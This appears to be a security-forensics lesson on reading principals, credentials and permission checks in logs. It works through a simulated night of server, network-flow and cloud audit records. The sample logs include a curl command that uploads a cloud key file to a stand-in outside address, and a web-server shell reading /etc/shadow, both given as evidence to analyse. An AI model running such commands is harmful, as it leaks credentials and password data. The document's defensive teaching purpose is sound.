## Principals, Credentials, and Permissions

### Advance Organizer

An investigation keeps asking **"who did this?"** Logs seem to answer by printing a name. This unit shows what that name does and does not tell you.

You already have two tools:

- **A log line is a witness statement** (ch00.it01): it reports what one system saw, and no more.
- **Programs, processes, and who runs them** (ch00.it02): every running process has a process ID, a parent, and a user ID it runs as.

Later you will rebuild attack timelines, write detection rules, measure alert noise, and plan containment (cutting off an attacker's access). All of that depends on reading identity correctly, so this unit covers only that.

> [!question] Entry Prediction  
> A server writes this record. SSH is a program for logging in to a machine over the network.
>
> 
>
```text
2026-03-14T02:14:07Z build01 sshd: Accepted publickey for maria from 198.51.100.77 port 51544 key=SHA256:q7Lx
```
>
> Which statement is this record the best evidence for? Commit to one before opening the answer.
>
> - **A.** Maria logged in.
> - **B.** Someone holding a particular secret key was accepted as the account `maria`.
> - **C.** An attacker broke into Maria's account.

> [!check]- Answer & Why  
> **B.** The server checked that whoever connected holds the private half of a key registered to the account `maria`. It did not see a face.
>
> **A** adds a claim about a human that the server never tested. **C** adds a claim about intent that nothing in this one line supports. `key=SHA256:q7Lx` is a shortened *fingerprint*, a label saying which key was used. It is not the secret itself.

---

### Intuition to Formalism (Concreteness Fading)

#### Concrete: one night on `build01`

`build01` is a company server with the IP address `10.0.4.21`. Three different witnesses recorded events on the same night. The records below are **simplified for teaching**, and real formats differ.

**Witness 1: the server's login and process records**

```text
02:14:07Z login  user=maria src_ip=198.51.100.77 method=publickey result=Accepted
02:14:09Z start  pid=4100 ppid=4021 user=maria cmd="bash"
02:14:31Z start  pid=4133 ppid=4100 user=maria cmd="cat /home/maria/.cloud/keys"
02:14:52Z start  pid=4140 ppid=4100 user=maria cmd="curl -T /home/maria/.cloud/keys https://203.0.113.50/u"
```

`bash` is the program that reads typed commands, `cat` prints a file, and here `curl -T` uploads a file to a web address. Process 4021 is the SSH service that accepted the login.

**Witness 2: a network flow record** (who connected to whom, and how much was sent)

```text
02:14:52Z flow src=10.0.4.21 dst=203.0.113.50 dst_port=443 bytes_out=2310 content=encrypted
```

This is *egress* (outbound) traffic. It is encrypted, so the witness saw the envelope but could not read the letter.

**Witness 3: the cloud provider's audit log.** This records requests made to the company's rented cloud services. A **role** is an identity with its own set of allowed actions, which others can borrow for a limited time. `AssumeRole` is the request to borrow one.

```text
02:19:40Z action=AssumeRole     principal=user/maria        key_id=AKIAEXAMPLE111 src_ip=203.0.113.50
          target=role/prod-deployer  session_name=maria-deploy  result=Allowed
          issued_key_id=ASIAEXAMPLE222  expires=03:19:40Z
02:21:05Z action=GetSecretValue principal=role/prod-deployer key_id=ASIAEXAMPLE222 src_ip=203.0.113.50
          resource=secret/prod-db  result=Allowed
02:22:18Z action=CreateUser     principal=role/prod-deployer key_id=ASIAEXAMPLE222 src_ip=203.0.113.50
          result=Denied
```

A *secret* here is a stored password or similar value. `prod-db` suggests the one for the live database.

#### Representational: three questions per record

Three new terms let you take any of these lines apart.

| Term | Plain meaning | Question it answers | Examples |
| --- | --- | --- | --- |
| **Principal** | A named identity that a system makes decisions about. It is an account or role, **not a human**. | Who is *claimed* to be acting? | Linux user `maria`, cloud user `maria`, role `prod-deployer` |
| **Credential** | Something presented to prove the claim to be a principal | What *proved* the claim? | Password, private key, cloud access key, temporary key |
| **Permission check** | The system's allow-or-deny decision for one action on one thing | What does that identity *allow*? | May `maria` read this file? May this role create a user? |

You will also see credential checking called *authentication* and permission checking called *authorization*.

A fourth question stays open: **who was actually holding the credential?** Call that the **actor**, meaning the real person or program.

```mermaid
flowchart LR
    A["Actor: person or program<br/>(the record does not prove who)"] -->|presents| C["Credential<br/>password, key, token"]
    C -->|system accepts it| P["Principal<br/>named identity"]
    P -->|requests an action| K{"Permission check"}
    K -->|allow| Y["Action happens"]
    K -->|deny| N["Action refused"]
    style A stroke-dasharray: 5 5
```

#### Worked example: the login line

| Step | Reading | Why |
| --- | --- | --- |
| 1. Find the principal | Linux user `maria` on `build01` | The `user` field names the account the server will treat this connection as. |
| 2. Find the credential | A private key, shown by `method=publickey` | The server accepts whoever can prove they hold the key registered for this account. |
| 3. Find the permission check | Was this connection allowed to open a session as `maria`? Yes. | `result=Accepted` records that decision. Later actions get their own checks. |
| 4. State the limit | The actor is unknown | Maria, a thief with a copy of her key file, or harmful software on her laptop could all produce this line. |

#### Faded example 1: the `AssumeRole` line

> [!question] Fill in the blanks  
> For the `02:19:40Z` record:
>
> 1. The principal making the request is ______.
> 2. The credential it presented is identified by ______.
> 3. The permission check asked whether ______.
> 4. The request produced a new ______, which later records show as ______.

> [!check]- Answer & Why
>
> 1. **Cloud user `maria`.** This is a different principal from Linux user `maria`. Two separate systems use the same name.
> 2. **`AKIAEXAMPLE111`.** The key ID says *which* access key was used. The secret part that proves possession is not logged.
> 3. **Cloud user `maria` may borrow the role `prod-deployer`.** The answer was Allowed.
> 4. A new **temporary credential**, shown as **`ASIAEXAMPLE222`**. Seeing that ID in later records ties those requests back to this one borrowing event, and so to the original access key.

#### Faded example 2: the denied request

> [!question] Your turn, with less support  
> For the `02:22:18Z` record, state the principal, the credential, and the permission result. Did the credential fail?

> [!check]- Answer & Why  
> The principal is role `prod-deployer`, the credential is temporary key `ASIAEXAMPLE222`, and the permission result is **Denied**.
>
> The credential did **not** fail. The system recognized the requester and then refused this particular action. A denial still matters to an investigator, because it shows that someone holding this credential *tried* to create a new account.

#### Abstract: the invariant rule

For a request that a system is asked to approve:

$$
\text{decision} = \text{check}(\text{principal},\ \text{action},\ \text{resource})
$$

A credential determines **which principal** goes into that check. The rules may also consider other conditions, such as the source address. Nothing in this chain establishes **which human** is behind the principal.

> **An accepted credential proves that the system's test was passed. It does not prove that the owner passed it.**

---

### First-Principles Mechanism & Misconceptions

#### Why the system cannot know the person

A computer receives only data over a connection. It can test whether that data demonstrates knowledge or possession of something: the right password, or a correct response that requires the private key. Anyone or anything with that material can pass the same test.

A hotel key card works similarly, because the door reads the card and not your face. The comparison breaks in one important way. A stolen card is missing from your pocket, but a **copied** digital key leaves the original where it was. The owner may notice nothing.

#### How the principal travels after login

This connects to process trees (ch00.it02). The SSH service checks the key at login, then starts `bash` as user `maria`. A child process normally runs as the same user as its parent. So `cat` and `curl` act as `maria` **without presenting the key again**.

When `cat` opens the file, Linux checks the process's user ID against the file's permissions. The file belongs to `maria`, so reading it is allowed. The permission system worked as designed, even if the actor was a thief.

Two boundary conditions:

- **The principal can change.** `sudo` runs a command as another account, often `root` (user ID 0, which ordinary file permissions do not stop). Linux audit records can keep the original login account in a separate field called `auid`.
- **No new login is needed.** If someone tricks an already running web program into running their commands, those commands act as that program's user.

#### Misconception: "A successful login proves the owner is acting"

> [!question] Predict  
> Suppose the login had come from Maria's usual home address, using her usual key. Would that prove she typed the commands?

> [!check]- Answer & Why  
> **No.** It would make some explanations less likely, such as a stranger connecting from elsewhere. Harmful software on her own laptop could still use her key from her own address.

**Refute:** A login record reports that a credential was accepted. Passwords can be guessed or reused, and key files can be copied.

**Repair:** Write "**the account `maria` was used**", not "Maria did it." Then look for evidence about the actor: what happened next, whether Maria confirms the activity, and what her own device recorded.

#### Separating observation from inference

| Claim about the night | Status |
| --- | --- |
| `curl` was started as `maria` with that file and address | Recorded by the server |
| `build01` sent 2,310 bytes to `203.0.113.50` | Recorded by the flow witness |
| Those bytes carried the key file | `[Inference]` from the command, address, and time. The content was not readable, and a start record does not show the upload succeeded. |
| `AKIAEXAMPLE111` was stored in that file | `[Inference]` from the file path and the later cloud requests from the same address |
| Maria stole the database secret | **Not supported** |

#### Why this changes the response

- **Blocking an address does not cancel a credential.** A copied key can be presented from another address unless a permission rule prevents it.
- **Shutting down `build01` does not cancel `ASIAEXAMPLE222`.** The cloud accepts that temporary key wherever it is presented, until it expires or the role's access is cut off. A hasty shutdown can also destroy evidence about running processes.
- **More records are not automatically more answers.** A thousand extra flow records like the one above would still name no principal.

---

### Contrasting Cases

| Case | Simplified record | Credential proved? | Permission outcome | What you may conclude |
| --- | --- | --- | --- | --- |
| Accepted login | `user=maria method=password result=Accepted` | Yes | Session allowed | A valid password for `maria` was presented. |
| Failed login | `user=admin method=password result=Failed` | No | No session | A name was *claimed* but not proved. |
| Refused action | `principal=role/prod-deployer action=CreateUser result=Denied` | Yes, the requester was recognized | Action refused | The role was not allowed to do this. |
| **Non-example:** flow record | `src=10.0.4.21 dst=203.0.113.50 dst_port=443` | Not recorded | Not recorded | An **address** is neither a principal nor proof of one. |

A second trap is `session_name=maria-deploy`. In the `AssumeRole` request, the requester supplies this label. Unless the role's rules restrict it, someone else could choose a reassuring name. Treat it as a note the requester wrote, not as proof.

---

### Exit Check (Unassisted Production)

Answer each from memory before opening it.

> [!question] 1. Mechanism recall  
> Explain, in your own words, why an accepted login does not identify the human. Use all three new terms.

> [!check]- Answer & Why  
> A system accepts a **credential** and treats the request as coming from the matching **principal**. A **permission check** then decides what that principal may do. The test is about knowing or holding something, which more than one person or program can do, so the actor is not established.

> [!question] 2. Discrimination  
> Label each as a *credential failure*, a *permission denial*, or *no identity information*.
>
> - **X:** `flow src=10.0.4.30 dst=192.0.2.9 dst_port=443`
> - **Y:** `user=li action=read file=/srv/payroll.csv result=Permission denied`
> - **Z:** `login user=li method=password result=Failed`

> [!check]- Answer & Why
>
> - **X: no identity information.** It has addresses and a port, but no account, role, or proof.
> - **Y: permission denial.** A process already running as `li` asked to read a file and was refused.
> - **Z: credential failure.** Someone claimed to be `li` and did not prove it.
>
> Neither Y nor Z tells you whether the real Li was involved.

> [!question] 3. Novel transfer  
> A source-code hosting service records:
>
> 
>
```text
09:02:11Z action=repo.download actor=ci-bot token_id=tok_91 src_ip=192.0.2.200 result=Allowed
```
>
> `ci-bot` is an account for an automated build server, and a *token* is a long secret string used as proof. The build server's address is `10.0.4.40`, and it normally reaches this service from the company address `198.51.100.10`.
>
> (a) What is the principal, despite the field name? (b) What can you conclude? (c) Would shutting down the build server stop further downloads?

> [!check]- Answer & Why  
> **(a)** The principal is `ci-bot`. This log calls the field `actor`, but it records an account, not proof of who operated it. Read what a field means, not only what it is called.
>
> **(b)** A request using token `tok_91` was accepted as `ci-bot` from an unexpected address, and the download was allowed. A copied token is one explanation to investigate `[Inference]`. A change in the company's network setup is another.
>
> **(c)** **Not necessarily.** A copied token works independently of the original machine. If it is stolen, the access ends when the service stops accepting that token (revocation) or when it expires. You would also need to check for other credentials the actor obtained.

> [!question] 4. Spiral link: process tree
>
> 
>
```text
pid=800  ppid=1    user=www-data cmd="nginx: worker process"
pid=912  ppid=800  user=www-data cmd="sh"
pid=913  ppid=912  user=www-data cmd="cat /etc/shadow"
```
>
> `nginx` is a web server program, `sh` is a command reader like `bash`, and `/etc/shadow` holds protected password data that `www-data` cannot normally read. There is no login record.
>
> Which principal is acting? Would the read be allowed? Does the missing login mean that nothing is wrong?

> [!check]- Answer & Why  
> The principal is **`www-data`**, inherited down the tree from the web server process. The read should be **denied**, because `www-data` normally lacks permission for that file.
>
> The missing login is **not reassuring**. A web server starting a command reader is unusual enough to investigate. One possible explanation is that someone tricked the web program into running commands `[Inference]`, which would need no login or password for `www-data`.

---

### Retention Anchors

**Primitives**

- **Principal:** the identity a system records and makes decisions about
- **Credential:** what was presented to prove the claim to that identity
- **Permission check:** allow or deny, for one action on one resource
- **Actor:** whoever really held the credential or drove the process

**Causal edges**

- Credential accepted → request treated as the principal
- Principal + action + resource → permission check → allow or deny
- Parent process → child normally runs as the same user
- Role borrowed → new temporary credential with the role's permissions
- Credential copied → someone else can pass the same test

**Refuted**

- ~~A successful login proves the owner acted.~~ It shows that a credential for the account was accepted.
- ~~Shutting down the affected machine ends the access.~~ Copied credentials can keep working elsewhere.

**The sentence to carry forward:** *This principal was accepted using this credential and was allowed or denied this action; the actor still needs evidence.*
